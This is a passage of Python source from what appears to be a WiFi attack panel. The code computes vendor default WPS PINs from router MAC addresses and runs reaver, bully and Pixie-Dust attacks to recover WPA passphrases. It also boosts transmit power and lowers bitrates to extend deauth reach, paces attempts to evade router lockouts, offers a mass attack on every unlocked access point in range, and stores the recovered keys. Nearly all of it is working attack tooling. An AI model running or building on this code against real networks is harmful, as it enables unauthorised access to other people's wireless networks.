                    m = _SIMPLE_RX.match(line)
                    if m:
                        add(m.group(1), m.group(2))
        except OSError:
            continue
    _KNOWN_PIN_CACHE = db
    return db


def known_pins_for(bssid):
    """Documented known PINs for this AP's OUI, best-first (empty if none)."""
    oui = re.sub(r"[^0-9A-Fa-f]", "", bssid or "")[:6].upper()
    return list(_load_known_pins().get(oui, []))


# Which computed algorithm each vendor FAMILY is known to use for its factory
# WPS PIN — the same vendor→algorithm associations airgeddon uses. Detection is
# by the OUI vendor string. "serial" families (Arcadyan/Vodafone) need the
# device serial, which is NOT in the BSSID (fetched passively via wash -j); every
# other family's PIN is fully computable from the BSSID alone. A match only
# floats that algorithm to the TOP of the candidate list and lets the panel name
# it — nothing is ever dropped, so a mis-labelled OUI still tries every PIN.
_VENDOR_ALGO_TABLE = [
    (("arcadyan", "astoria", "vodafone easybox"), ("serial", "Arcadyan/Vodafone")),
    (("d-link", "dlink"),                          ("mac", "D-Link", ["D-Link", "D-Link+1"])),
    (("asus", "asustek"),                          ("mac", "ASUS", ["ASUS"])),
    (("realtek", "ralink", "airocon", "belkin"),   ("mac", "Airocon-Realtek", ["Airocon"])),
    (("easybox", "astoria", "vodafone"),           ("mac", "EasyBox", ["EasyBox"])),
    (("broadcom", "cisco", "linksys", "technicolor",
      "sagemcom", "zyxel", "actiontec", "sercomm"), ("mac", "ComputePIN", ["ComputePIN"])),
]


def vendor_pin_profile(vendor):
    """Classify an OUI vendor string into its known default-PIN algorithm.

    Returns (kind, label, algo_keys): kind is "serial" (Arcadyan family — needs
    the device serial, offer wash -j), "mac" (computable straight from the BSSID,
    algo_keys lists the candidate labels to float to the top) or "" (no
    vendor-specific default — the full computed set is still tried, just in its
    default order). Honest by construction: it only reorders + labels real PINs.
    """
    v = (vendor or "").lower()
    for names, prof in _VENDOR_ALGO_TABLE:
        if any(n in v for n in names):
            return (prof[0], prof[1], prof[2] if len(prof) > 2 else [])
    return ("", "", [])


def wps_pin_candidates(bssid, arcadyan_serial=None, vendor=None):
    """Likely WPS PINs for an AP: computed-from-BSSID first, then known defaults.

    Order (best-first): the Arcadyan/Vodafone PIN (ONLY when a real 4-digit
    serial is supplied — it's the single most likely PIN for that router), then
    documented per-OUI PINs from the known-PIN database, then every computable
    vendor algorithm (identical math to wpspin / airgeddon) — ComputePIN N-bit
    variants, D-Link, D-Link+1, ASUS, Airocon-Realtek and EasyBox, all derived
    from the AP's MAC and finished with a valid WPS checksum — then the
    documented generic factory defaults. When `vendor` is known, THAT family's
    algorithm is floated to the front of the computed block (same vendor→algo
    mapping airgeddon uses) so the single most-likely PIN for this exact router
    is tried first — without dropping any of the others. De-duplicated. Every
    PIN here is real: computed PINs are checksum-valid, factory defaults are
    documented hardcoded PINs routers accept as-is (reaver tries them verbatim
    via -p), and Arcadyan is only added with its real serial — never a BSSID-only
    guess. The full ~11,000-PIN keyspace stays available via online brute.
    """
    return [p for p, _ in wps_pin_candidates_labeled(
        bssid, arcadyan_serial, vendor)]


def wps_pin_candidates_labeled(bssid, arcadyan_serial=None, vendor=None):
    """Same candidates as wps_pin_candidates(), but each carries the NAME of the
    algorithm it came from — [(pin, label)] — so the UI can show which math it's
    trying and star the vendor-prioritized one. De-duplicated by PIN (first label
    wins). This is the single source of truth; wps_pin_candidates() wraps it."""
    hexmac = re.sub(r"[^0-9A-Fa-f]", "", bssid or "")
    computed = []                        # (algo_label, pin), order = priority
    if len(hexmac) == 12:
        mac = int(hexmac, 16)
        b = [int(hexmac[i:i + 2], 16) for i in range(0, 12, 2)]
        for bits in (24, 28, 32, 36, 40, 44, 48):      # ComputePIN N-bit
            computed.append(("ComputePIN",
                             _wps_full_pin((mac & ((1 << bits) - 1)) % 10000000)))
        computed.append(("ComputePIN",
                         _wps_full_pin(int(hexmac[6:], 16) % 10000000)))  # NIC
        computed.append(("D-Link",   _wps_full_pin(_dlink_seed(mac))))
        computed.append(("D-Link+1", _wps_full_pin(_dlink_seed(mac + 1))))
        computed.append(("ASUS",     _wps_full_pin(_asus_seed(b))))
        computed.append(("Airocon",  _wps_full_pin(_airocon_seed(b))))
        computed.append(("EasyBox",  _wps_full_pin(_easybox_seed(hexmac))))
    # Float the detected vendor's own algorithm(s) to the front (stable sort →
    # everything else keeps its order). Reorder only; nothing is dropped.
    _, _, want = vendor_pin_profile(vendor)
    if want:
        rank = {k: i for i, k in enumerate(want)}
        computed.sort(key=lambda lp: rank.get(lp[0], len(want)))
    labeled = []
    if (arcadyan_serial and re.fullmatch(r"[0-9]{4}", arcadyan_serial)
            and len(hexmac) == 12):
        labeled.append((_arcadyan_pin(arcadyan_serial, hexmac[-4:]),
                        "Arcadyan/Vodafone (serial)"))
    for p in known_pins_for(bssid):          # documented per-OUI known PINs
        labeled.append((p, "documented default"))
    for lab, p in computed:
        labeled.append((p, lab))
    for p in WPS_DEFAULT_PINS:
        labeled.append((p, "factory default"))
    seen, out = set(), []
    for p, lab in labeled:
        if len(p) == 8 and p not in seen:
            seen.add(p)
            out.append((p, lab))
    return out


# reaver/pixiewps lines that show the live crypto calculation — highlighted.
_PIXIE_CALC = ("pixiewps", "e-hash", "e-s1", "e-s2", "pke", "pkr", "authkey",
               "psk1", "psk2", "prng", "seed", "nonce", "time taken", "[p]",
               "mode:", "dh key", "enrollee", "registrar")


# Per-engine parse rules. reaver and bully phrase their output differently;
# each ruleset says how to spot the recovered PIN / key, which lines are a real
# protocol NACK ("this PIN is wrong") vs. mere link noise, and what to show.
# bully's success lines quote the values (PIN : '12345670' / KEY : 'secret',
# also "Pin is …"/"found"); attempt/"trying" lines are NOT matched, so a mid-
# run guess is never mistaken for the result. Every bully line is streamed live
# anyway, so a recovered key is visible even if a pattern ever misses it.
_WPS_RULES = {
    "reaver": {
        # Case-insensitive so a reaver/pixiewps build that cases its success
        # line differently ("WPS pin:", "WPA psk:") can never hide a recovered
        # credential. Still anchored to the SUCCESS phrasing, so a "Trying pin"
        # attempt line is never mistaken for the result.
        "pin": re.compile(r"(?i)WPS PIN:\s*'?([0-9]+)"),
        "psk": re.compile(r"(?i)WPA PSK:\s*'?(.*?)'?\s*$"),
        "proto": ("transaction failed", "0x04", "0x02"),
        "link": ("receive timeout", "resend_last_packet"),
        "show": ("pixie", "pin", "psk", "pixiewps", "trying", "wps",
                 "key", "lock", "timeout"),
    },
    "bully": {
        # Matches bully's real success phrasings — `Pin is '12345670'`,
        # `PIN   : '12345670'`, and the standalone Pixie line
        # `[Pixie-Dust] PIN FOUND: 12345670` (the `:` after FOUND needs the
        # keyword branch to tolerate a separator, or that recovered PIN is lost
        # when the follow-up key exchange fails after M3). A keyword OR a `:`/`=`
        # is still required between "pin" and the digits, so an attempt/counter
        # line (`pin 12345670` with neither) can never false-positive.
        "pin": re.compile(
            r"(?i)\bpin\b\s*(?:(?:is|found|cracked)\b\W*|[:=]\s*)'?([0-9]{7,8})"),
        "psk": re.compile(r"(?i)\bkey\b\s*(?:is|found|cracked|[:=])\s*'([^']*)'"),
        "proto": ("wps negotiation failed", "pin is wrong", "nack"),
        "link": ("timeout", "no response", "resend"),
        "show": ("pixie", "pin", "key", "wps", "nack", "assoc",
                 "rx(", "tx(", "timeout", "lock"),
    },
}


def _wps_capture(cmd, timeout, max_fails=0, live=False,
                 count_link_noise=True, engine="reaver"):
    """Run a reaver/bully command, stream output, return (pin, psk).

    A watchdog kills the engine after `timeout` seconds even if it goes
    completely silent (a stalled or WPS-locked AP otherwise hangs the read
    forever). With max_fails > 0, bail after that many failures — stops the
    engine endlessly re-trying one unresponsive PIN.
    count_link_noise decides whether a weak/lossy link (receive-timeouts,
    endless resends) counts toward max_fails. Leave it True to detect a card
    that simply can't associate (Pixie / full brute). Set it False when a
    SPECIFIC PIN is under test: there only a real WPS NACK means "this PIN is
    wrong" — link noise must NOT abort what could be the CORRECT PIN mid-exchange.
    With live=True, stream EVERY line and highlight the pixiewps calculation
    (seed, PSK1/PSK2, hashes, timing) so the whole attack is visible as it runs.
    `engine` selects the parse rules (reaver | bully).
    """
    rules = _WPS_RULES.get(engine, _WPS_RULES["reaver"])
    pin = psk = None
    fails = 0
    tool = cmd[0]
    # reaver/bully block-buffer stdout when it's a pipe (not a TTY), so output
    # would stall unseen. stdbuf -oL forces line buffering → true live stream.
    if shutil.which("stdbuf"):
        cmd = ["stdbuf", "-oL", "-eL"] + cmd
    try:
        # start_new_session: run reaver/bully as its OWN process-group leader so
        # _stop can kill the whole group — reaver spawns pixiewps, and a plain
        # terminate would leave that grandchild running (still on-air) after the
        # operator stopped the attack.
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE,
                                stderr=subprocess.STDOUT, text=True, bufsize=1,
                                start_new_session=True)
    except FileNotFoundError:
        warn(f"{tool} is not installed — can't run this attack")
        return None, None
    watchdog = threading.Timer(timeout, lambda: _stop(proc))
    watchdog.start()
    try:
        for line in proc.stdout:
            line = line.rstrip()
            low = line.lower()
            if live:
                # Suppress the low-level packet-debug flood (send_packet /
                # 80211.c / resend spam) — it's still counted below for the
                # bail-out, just not printed, so the view stays readable.
                noise = ("send_packet called" in low or "80211.c:" in low
                         or "send.c:" in low)
                if line.strip() and not noise:
                    if any(t in low for t in _PIXIE_CALC):
                        print(f"    {NEON_CYAN}{line}{RESET}")       # the math
                    elif "pin:" in low or "psk:" in low or "key" in low \
                            or "pixie-dust" in low:
                        print(f"    {NEON_GREEN}{BOLD}{line}{RESET}")  # results
                    else:
                        print(f"    {GHOST}{line}{RESET}")
            elif any(k in low for k in rules["show"]):
                print(f"    {GHOST}{line}{RESET}")
            # A WPS NACK / 0x02 / 0x04 transaction failure is the AP saying
            # "that PIN (half) was rejected" — a real verdict. Receive-timeouts
            # and endless resends are just a weak/lossy link, NOT a verdict:
            # counting them toward max_fails can abandon the CORRECT PIN mid-
            # exchange. So protocol NACKs always count; link noise counts only
            # when the caller wants it (detecting a card that can't associate).
            proto_fail = any(t in low for t in rules["proto"])
            link_fail = any(t in low for t in rules["link"])
            if proto_fail or (link_fail and count_link_noise):
                fails += 1
                if max_fails and fails >= max_fails:
                    break
            m = rules["pin"].search(line)
            if m:
                pin = m.group(1)
            m = rules["psk"].search(line)
            if m and m.group(1):
                psk = m.group(1)
            if psk:
                break
    finally:
        watchdog.cancel()
        _stop(proc)
    return pin, psk


def _reaver_capture(cmd, timeout, max_fails=0, live=False,
                    count_link_noise=True):
    """Back-compat alias — existing reaver call sites keep working unchanged."""
    return _wps_capture(cmd, timeout, max_fails, live, count_link_noise,
                        engine="reaver")


def _disable_power_save(iface):
    """Turn WiFi power-save OFF so the radio stays awake to hear weak, distant
    replies instead of napping between beacons. This is a pure RECEIVE-range win
    with zero on-air cost — it transmits nothing. Best-effort: some drivers don't
    expose power_save in monitor mode, in which case iw just errors and we move
    on. Returns True only if the driver actually accepted it (never claims a
    change that didn't happen)."""
    if not shutil.which("iw"):
        return False
    _mark_rf_touched()
    return run(["iw", "dev", iface, "set", "power_save", "off"]).returncode == 0


def _disable_all_power_save():
    """Run `iw dev <iface> set power_save off` on EVERY wireless interface at
    launch — so not just the primary monitor card but any 2nd/3rd radio used for
    capture/harvest stays awake for faint, distant frames. Pure RX-range win, zero
    TX. Best-effort per card; reports how many actually accepted it."""
    n = 0
    for i in wireless_interfaces():
        if _disable_power_save(i):
            n += 1
    if n:
        ok(f"power-save OFF on {BOLD}{n}{RESET} radio(s) "
           f"{GHOST}(auto — awake for weak/distant frames){RESET}")
    return n


def _lock_low_rate(iface):
    """Lock TX to the slow legacy 2.4 GHz rates (1-11 Mbps). A frame sent at
    1 Mbps tolerates far more path loss than a high-MCS frame, so injected
    deauth/probe frames physically reach farther — the honest 'more range' lever
    beyond raw TX power, paid for in throughput. Best-effort: many drivers reject
    a bitrate set in monitor mode. Returns True only if the driver accepted it."""
    if not shutil.which("iw"):
        return False
    _mark_rf_touched()
    return run(["iw", "dev", iface, "set", "bitrates",
                "legacy-2.4", "1", "2", "5.5", "11"]).returncode == 0


def _max_txpower(iface):
    """Ask the card for max TX power (helps reach far targets) and keep the radio
    awake (power-save off, a pure RX-range win). Returns the achieved dBm only if
    it's a real positive value — many cards report 0.00 in monitor mode or ignore
    the request, and we don't want to claim a false boost or leave the radio
    worse, so in that case we report nothing."""
    if shutil.which("iw"):
        _mark_rf_touched()
        _disable_power_save(iface)
        run(["iw", "dev", iface, "set", "txpower", "fixed", "3000"])
    m = re.search(r"txpower\s+([\d.]+)\s*dBm",
                  capture(["iw", "dev", iface, "info"]))
    try:
        if m and float(m.group(1)) >= 1.0:
            return m.group(1)
    except ValueError:
        pass
    return None


def wash_device_info(iface, bssid, seconds=25):
    """One passive `wash -j` scan (wash only LISTENS — transmits nothing) that
    pulls every WPS device field the beacon advertises for this BSSID:
    serial (last 4 digits, what the Arcadyan algorithm needs), model name/number,
    device name and manufacturer. Returns a dict with whatever was actually
    present — never fabricates; a missing field is simply absent. Same data
    source as airgeddon's wash_json_scan."""
    info = {}
    if not shutil.which("wash"):
        return info
    cmd = ["wash", "-i", iface, "--scan", "-j"]
    if shutil.which("timeout"):
        cmd = ["timeout", "-s", "SIGTERM", str(seconds)] + cmd
    try:
        out = subprocess.run(cmd, capture_output=True, text=True,
                             timeout=seconds + 10).stdout
    except (subprocess.TimeoutExpired, OSError):
        return info
    bss = (bssid or "").upper()
    for line in out.splitlines():
        if bss not in line.upper():
            continue
        m = re.search(r'"wps_serial"\s*:\s*"([^"]*)"', line)
        if m:
            tail = m.group(1)[-4:]
            if re.fullmatch(r"[0-9]{4}", tail):
                info["serial"] = tail
        for field, key in (("wps_model_name", "model"),
                           ("wps_model_number", "model_no"),
                           ("wps_device_name", "device"),
                           ("wps_manufacturer", "vendor")):
            m = re.search(r'"%s"\s*:\s*"([^"]+)"' % field, line)
            if m and m.group(1).strip():
                info[key] = m.group(1).strip()[:40]
        if info:
            break
    return info


def wash_serial(iface, bssid, seconds=25):
    """Last-4-digit WPS serial for the Arcadyan algorithm (passive). Thin wrapper
    over wash_device_info(); None means 'not obtained', never fabricated."""
    return wash_device_info(iface, bssid, seconds).get("serial")


def wps_scan(iface, seconds=15):
    """Run `wash` to list WPS-enabled APs. Returns a list of dicts."""
    cmd = ["wash", "-i", iface]
    if shutil.which("timeout"):
        cmd = ["timeout", str(seconds)] + cmd
    out = ""
    try:
        if cmd[0] == "timeout":
            out = subprocess.run(cmd, capture_output=True, text=True).stdout
        else:
            proc = subprocess.Popen(cmd, stdout=subprocess.PIPE,
                                    stderr=subprocess.DEVNULL, text=True)
            try:
                out = proc.communicate(timeout=seconds)[0]
            except subprocess.TimeoutExpired:
                proc.terminate()
                out = proc.communicate()[0] or ""
    except Exception:  # noqa: BLE001
        return []

    # Modern wash: BSSID Ch dBm WPS Lck Vendor ESSID. The vendor column is
    # optional across versions, so capture it only when a word precedes the
    # ESSID (regex backtracking keeps the ESSID intact when it's absent).
    rx = re.compile(r"^([0-9A-Fa-f:]{17})\s+(\d+)\s+(-?\d+)\s+(\S+)\s+"
                    r"(\S+)(?:\s+(\S+))?\s+(.*)$")
    # Fallback for a row that stops at the lock column — a hidden-SSID WPS AP
    # printed with NO trailing whitespace fails the ESSID group above and would
    # otherwise be silently dropped from the target list. Match the 5 core
    # columns alone so the AP still registers (as <hidden>).
    rx_min = re.compile(r"^([0-9A-Fa-f:]{17})\s+(\d+)\s+(-?\d+)\s+(\S+)\s+"
                        r"(\S+)\s*$")
    aps = {}
    for line in out.splitlines():
        s = line.strip()
        m = rx.match(s)
        if m:
            bssid, ch, dbm, ver, lck, vendor, essid = m.groups()
        else:
            m = rx_min.match(s)
            if not m:
                continue
            bssid, ch, dbm, ver, lck = m.groups()
            vendor = essid = None
        aps[bssid.upper()] = {
            "bssid": bssid, "channel": ch, "power": dbm, "wps": ver,
            "locked": lck, "vendor": vendor or "",
            "essid": (essid or "").strip() or "<hidden>",
        }
    return list(aps.values())


def annotate_wps(state, seconds=14):
    """Passive `wash` pass that tags each AP on the map with its WPS state
    ('wps_ver' + 'wps_locked' on the AP dict). WPS-ON + UNLOCKED is a fast ONLINE
    win — Pixie-Dust / reaver can pull the PSK directly, often in seconds — so the
    scan/target views flag it. Listen-only, zero TX, real wash output; an AP simply
    stays untagged if wash never saw a WPS IE. Returns the number tagged."""
    if state.get("offline") or not shutil.which("wash") or not state.get("iface"):
        return 0
    try:
        rows = wps_scan(state["iface"], seconds)
    except Exception:  # noqa: BLE001
        return 0
    by = {r["bssid"].upper(): r for r in rows}
    n = 0
    for a in state.get("aps", []):
        r = by.get((a.get("bssid") or "").upper())
        if r:
            a["wps_ver"] = r.get("wps") or "?"
            a["wps_locked"] = str(r.get("locked", "")).strip().lower() in (
                "yes", "y", "1", "locked")
            n += 1
    return n


def _wps_tag(ap):
    """Compact coloured WPS marker for a target row: green WPS = enabled+unlocked
    (fast Pixie/reaver win), dim WPS🔒 = locked. '' when wash never saw WPS here."""
    if not ap.get("wps_ver"):
        return ""
    if ap.get("wps_locked"):
        return f" {GHOST}WPS·lck{RESET}"
    return f" {NEON_GREEN}WPS{RESET}"


# ─── Per-vendor WPS timing / lockout tuning ──────────────────────────────────
# reaver and bully stall for DIFFERENT reasons per router family, and the fix is
# timing, not a different PIN. Actiontec locks WPS after very few failed or
# incomplete PINs, then keeps ASSOCIATING while silently ignoring EAPOL-START —
# that is the "Receive timeout occurred" spin: associate OK, then nothing back.
# Sagemcom rate-limits the EAPOL exchange itself (default pacing is too fast, so
# every M-message times out) and its lock is slow to clear. These profiles ONLY
# retime real attempts and set how long to back off — they never fabricate a
# result. Matched by OUI vendor substring (same detection as the PIN table); any
# unlisted vendor keeps the neutral default, so nothing regresses.
#   recv_timeout  -> reaver -T   (seconds to wait for each WPS message)
#   min_delay     -> floor for the between-attempt pause; a user who set a LONGER
#                    delay keeps it, we only stop it going below the safe minimum
#   rate          -> reaver -r x:y   (sleep y s every x attempts; dodges lockout)
#   pixie_timeout -> watchdog for the single Pixie M1-M3 capture
#   pixie_fails   -> link/proto failures before abandoning Pixie for the fallback
#   lock_backoff  -> seconds to wait once the AP is SEEN WPS-locked, before the
#                    next engine/step (a reboot still clears a hard lock fastest)
_WPS_TUNE_TABLE = [
    (("actiontec",),
     {"recv_timeout": 3, "min_delay": 8,  "rate": "3:30",
      "pixie_timeout": 45, "pixie_fails": 4, "lock_backoff": 120}),
    (("sagemcom",),
     {"recv_timeout": 5, "min_delay": 12, "rate": "2:60",
      "pixie_timeout": 90, "pixie_fails": 5, "lock_backoff": 300}),
]
_WPS_TUNE_DEFAULT = {"recv_timeout": 5, "min_delay": 0, "rate": None,
                     "pixie_timeout": 60, "pixie_fails": 6, "lock_backoff": 60}


def wps_tuning(vendor):
    """Per-vendor reaver/bully timing + lockout profile (see _WPS_TUNE_TABLE).
    Only retimes real attempts; matched by OUI vendor substring, with a neutral
    default for anything unlisted. Returns a fresh dict (safe to mutate)."""
    v = (vendor or "").lower()
    for names, prof in _WPS_TUNE_TABLE:
        if any(n in v for n in names):
            t = dict(_WPS_TUNE_DEFAULT)
            t.update(prof)
            t["matched"] = True
            return t
    t = dict(_WPS_TUNE_DEFAULT)
    t["matched"] = False
    return t


def _wps_locked_now(iface, bssid, seconds=8):
    """True if a fresh, passive wash scan shows THIS BSSID WPS-locked. Lets the
    panel tell a real lockout ('associated but ignoring EAPOL-START') apart from
    a merely weak link, so it reports the true cause and backs off instead of
    spinning. Returns None when wash can't say (no wash / AP not seen in this
    pass) — it never guesses a lock state it didn't observe."""
    if not shutil.which("wash"):
        return None
    tgt = (bssid or "").upper()
    try:
        for a in wps_scan(iface, seconds):
            if a["bssid"].upper() == tgt:
                return a["locked"].lower().startswith(("y", "1"))
    except Exception:  # noqa: BLE001  — a failed re-scan must never crash the attack
        return None
    return None


def _wps_backoff(seconds):
    """Interruptible lockout cool-down. Prints a live remaining-time line so the
    operator always knows why the panel paused — never a silent hang. Ctrl-C
    SKIPS the wait and continues the attack now (it does not abort the attack)."""
    try:
        for rem in range(int(seconds), 0, -1):
            print(f"\r    {GHOST}lockout back-off — {rem:>3}s left "
                  f"(Ctrl-C to skip){RESET}", end="", flush=True)
            time.sleep(1)
        print("\r" + " " * 52 + "\r", end="", flush=True)
    except KeyboardInterrupt:
        print("\r" + " " * 52 + "\r", end="", flush=True)
        info("back-off skipped — continuing")


# ─── WPS result persistence (so recovered keys reach Results + Report) ───────
def _wps_resultfile(workdir):
    return os.path.join(workdir, "wps_recovered.jsonl")


def save_wps_result(workdir, essid, bssid, pin, psk):
    """Persist a REAL WPS recovery (only what was actually recovered) so it also
    shows in Results (r) and the Report (o). Returns True on write."""
    if not (pin or psk):
        return False
    rec = {"ts": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
           "essid": essid or "", "bssid": bssid or "",
           "pin": pin or "", "psk": psk or ""}
    try:
        with open(_wps_resultfile(workdir), "a", encoding="utf-8") as fh:
            fh.write(json.dumps(rec) + "\n")
        return True
    except OSError:
        return False


def target_memory(workdir):
    """What we ALREADY have for each network this engagement — derived purely
    from artifacts on disk, no extra state file to keep clean: recovered keys
    (hashcat potfile ESSIDs + WPS results) and capture files (named by the AP's
    last-6 BSSID). Returns {"cracked_essids": set, "capture_tags": set} so the
    target list can flag done networks and you never recapture / recrack one."""
    cracked = set()
    for hc in glob.glob(os.path.join(workdir, "*.hc22000")):
        for line in _hc_show(hc).splitlines():
            if ":" in line:
                essid, _ = _parse_potline(line)
                if essid:
                    cracked.add(essid.lower())
    for rec in load_wps_results(workdir):
        if rec.get("psk") and rec.get("essid"):
            cracked.add(rec["essid"].lower())
    tags = set()
    for c in list_captures(workdir):
        m = re.search(r"_([0-9A-Fa-f]{6})_", os.path.basename(c))
        if m:
            tags.add(m.group(1).upper())
    return {"cracked_essids": cracked, "capture_tags": tags}


def target_flags(mem, ap):
    """At-a-glance status for an AP from target_memory(): 'cracked', 'captured',
    or '' — so you can skip what's already done. Pure, no side effects."""
    if not mem:
        return ""
    essid = (ap.get("essid") or "").lower()
    tag = re.sub(r"[^0-9A-Fa-f]", "", ap.get("bssid", ""))[-6:].upper()
    if essid and essid != "<hidden>" and essid in mem["cracked_essids"]:
        return "cracked"
    if tag and tag in mem["capture_tags"]:
        return "captured"
    return ""


def load_wps_results(workdir):
    """All persisted WPS recoveries, oldest-first (each a dict)."""
    out = []
    try:
        with open(_wps_resultfile(workdir), encoding="utf-8") as fh:
            for line in fh:
                line = line.strip()
                if not line:
                    continue
                try:
                    out.append(json.loads(line))
                except ValueError:
                    continue
    except OSError:
        pass
    return out


def do_wps(state):
    """Scan for WPS and run a Pixie-Dust (or online PIN) attack on a target."""
    tools = state["tools"]
    if not tools.get("wash") or not (tools.get("reaver") or tools.get("bully")):
        warn("WPS needs wash + reaver (and/or bully)")
        info(f"{DIM}sudo pacman -S reaver pixiewps bully{RESET}")
        ask("press Enter to return to the panel", default="")
        return

    print(noise_line("p", state))
    # Fast path: Pixie-Dust EVERY unlocked WPS AP in one sweep (most keys, fastest).
    if ask("WPS: [t]arget one AP, or [a]ll unlocked (Pixie blitz)?",
           default="t").strip().lower().startswith("a"):
        _wps_blitz(state)
        ask("press Enter to return to the panel", default="")
        return

    secs = ask_int("WPS scan seconds (10-120)", 10, 120, default=15)
    info("scanning for WPS APs …")
    aps = wps_scan(state["iface"], secs)
    if not aps:
        warn("no WPS-enabled APs found in range")
        ask("press Enter to return to the panel", default="")
        return

    # Attack intent FIRST, so the OFFLINE (Pixie-Dust) path only ever lists the
    # APs you can actually run Pixie against. Pixie-Dust needs ONE live WPS
    # exchange, so a WPS-LOCKED AP can't be used — those are hidden in offline
    # mode (honest: not pixie-usable right now; a reboot clears the lock). We do
    # NOT claim the shown APs are pixie-VULNERABLE (that's chipset-dependent and
    # not knowable passively) — only that Pixie can be attempted against them.
    print(f"\n  {NEON_GREEN}▌ OFFLINE{RESET} {GHOST}Pixie-Dust — stealth, no "
          f"lockout{RESET}   {RED}▌ ONLINE{RESET} {GHOST}PIN/brute — loud{RESET}")
    offline_mode = ask("WPS mode — [1] offline Pixie-Dust  [2] online",
                       default="1").strip() != "2"

    def _ap_locked(a):
        return a["locked"].lower().startswith(("y", "1"))

    if offline_mode:
        usable = [a for a in aps if not _ap_locked(a)]
        hidden = len(aps) - len(usable)
        if not usable:
            warn("every WPS AP in range is LOCKED — Pixie-Dust needs one live "
                 "exchange, so none are usable right now. Reboot the target "
                 "(clears the lock) or choose an online mode.")
            ask("press Enter to return to the panel", default="")
            return
        if hidden:
            info(f"hiding {BOLD}{hidden}{RESET} WPS-LOCKED AP(s) — not usable "
                 f"with Pixie-Dust (reboot clears the lock)")
        aps = usable

    head = "PIXIE-USABLE WPS NETWORKS" if offline_mode else "WPS NETWORKS"
    print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}{head}{RESET}")
    print(f"    {BOLD}{'#':>2}  {'PWR':>4}  {'CHAN':>6}  {'LCK':>3}  "
          f"{'BSSID':<17}  {'VENDOR':<16}  ESSID{RESET}")
    for i, a in enumerate(aps, 1):
        lck = f"{RED}yes{RESET}" if a["locked"].lower().startswith(("y", "1")) \
            else f"{NEON_GREEN} no{RESET}"
        # Our OUI lookup is reliable from the BSSID alone — show it instead of
        # leaving the operator with reaver's "Vendor: Unknown" (reaver only
        # learns the vendor from a WPS exchange that may never complete).
        vend = (oui_vendor(a["bssid"]) or a.get("vendor", "") or "unknown")[:16]
        print(f"    {NEON_CYAN}{i:>2}{RESET}  {a['power']:>4}  "
              f"{fmt_channel(a):>6}  {lck}  {a['bssid']:<17}  "
              f"{GHOST}{vend:<16}{RESET}  {NEON_PURPLE}{a['essid']}{RESET}")
    ap = aps[ask_int("select WPS target ([Enter] = #1)", 1, len(aps),
                     default=1) - 1]

    if not scope_ok(state, ap):
        ask("press Enter to return to the panel", default="")
        return
    if ap["locked"].lower().startswith(("y", "1")):
        warn("WPS LOCKED — reboot clears it; panel still tries --ignore-locks.")

    bssid, ch, iface = ap["bssid"], ap["channel"], state["iface"]
    vendor = oui_vendor(bssid) or ap.get("vendor", "")
    if vendor:
        info(f"vendor: {BOLD}{vendor}{RESET} {GHOST}(OUI){RESET}")

    # WPS needs packet INJECTION — every attack frame (association, EAPOL-START,
    # the WPS messages) is transmitted to the AP. On a card that can't inject,
    # reaver AND bully stall at "Receive timeout" on EVERY AP. Tell the truth up
    # front instead of letting the operator watch endless timeout loops.
    if injection_blocked(state, "WPS"):
        ask("press Enter to return to the panel", default="")
        return
    # WPS is an active, injecting protocol: if the card can't TX on this AP's
    # channel (5 GHz DFS 'no-IR' / regdomain), reaver & bully would just spin at
    # "Receive timeout" forever. Tell the truth up front instead.
    if _warn_if_no_tx(iface, ap):
        info("WPS needs two-way frames and nothing can transmit on this channel "
             "— not attempting (it would only time out).")
        ask("press Enter to return to the panel", default="")
        return
    # Boost TX power so the card reaches weak/distant targets (helps a lot on a
    # far AP — your frames hit the router harder). RX is still card-limited.
    dbm = _max_txpower(iface)
    if dbm:
        info(f"TX → {BOLD}{dbm} dBm{RESET}")
    try:
        pwr = int(ap.get("power", 0))
        if pwr and pwr <= -80:
            warn(f"weak target ({pwr} dBm) — get closer or add an antenna.")
    except (ValueError, TypeError):
        pass
    reaver_ok = tools.get("reaver")
    bully_ok = tools.get("bully")
    pixie = reaver_ok and tools.get("pixiewps")        # reaver-driven pixiewps
    bully_pixie = bully_ok and tools.get("pixiewps")   # bully-driven pixiewps
    # Vendor-aware default-PIN treatment — the same courtesy every vendor now
    # gets. Every AP already has every computable algorithm tried (D-Link, ASUS,
    # Airocon, EasyBox, ComputePIN — all derived from the BSSID). Here we name
    # the detected vendor's OWN algorithm and float it to the top of the list;
    # and for the Arcadyan/Vodafone family — whose algorithm needs the device
    # SERIAL (not in the BSSID) — we offer to read it passively via wash -j.
    # Nothing is fabricated: the serial PIN is added only if a real 4-digit
    # serial comes back, and the float only reorders real, checksum-valid PINs.
    arcadyan_serial = None
    kind, label, _keys = vendor_pin_profile(vendor)
    short = (vendor or "").split()[0] if vendor else ""
    if kind == "serial" and shutil.which("wash"):
        if ask(f"{short or 'Arcadyan'} — fetch serial for its default PIN? "
               f"(passive) [Y/n]", default="y").lower().startswith("y"):
            info("passive wash -j scan …")
            dev = wash_device_info(iface, bssid)
            arcadyan_serial = dev.get("serial")
            # Surface everything the beacon gave up — useful target ID for the
            # report even when the serial itself doesn't come through.
            idbits = " · ".join(dev[k] for k in ("device", "model", "model_no")
                                if dev.get(k))
            if idbits:
                info(f"device: {BOLD}{idbits}{RESET}")
            if dev:        # persist so the report can show the model/device name
                state.setdefault("wps_device", {})[bssid.upper()] = dev
            if arcadyan_serial:
                ok(f"serial {BOLD}{arcadyan_serial}{RESET} → {label} PIN (top)")
            else:
                warn(f"no 4-digit serial — skipping {label}")
    elif kind == "mac":
        ok(f"{BOLD}{vendor}{RESET} → {label} default-PIN algorithm "
           f"{GHOST}(tried first){RESET}")
    elif known_pins_for(bssid):
        ok(f"{BOLD}{vendor or 'this OUI'}{RESET} → documented default PIN "
           f"{GHOST}(tried first){RESET}")
    elif vendor:
        info(f"{GHOST}{vendor}: no vendor-specific default — trying the full "
             f"computed set{RESET}")
    cands_labeled = wps_pin_candidates_labeled(bssid, arcadyan_serial, vendor)
    cands = [p for p, _ in cands_labeled]
    # The one algorithm label that counts as "the vendor's own pick" — starred
    # in the known-PIN run so the operator sees the smart-ordering land.
    star_label = ("Arcadyan/Vodafone (serial)" if kind == "serial"
                  else (_keys[0] if _keys else None))
    if offline_mode:
        # The offline intent was chosen up front and the list was already filtered
        # to pixie-usable APs — run Pixie-Dust directly, no second menu.
        if not (pixie or bully_pixie):
            warn("Pixie-Dust needs pixiewps (sudo pacman -S pixiewps)")
            ask("press Enter to return to the panel", default="")
            return
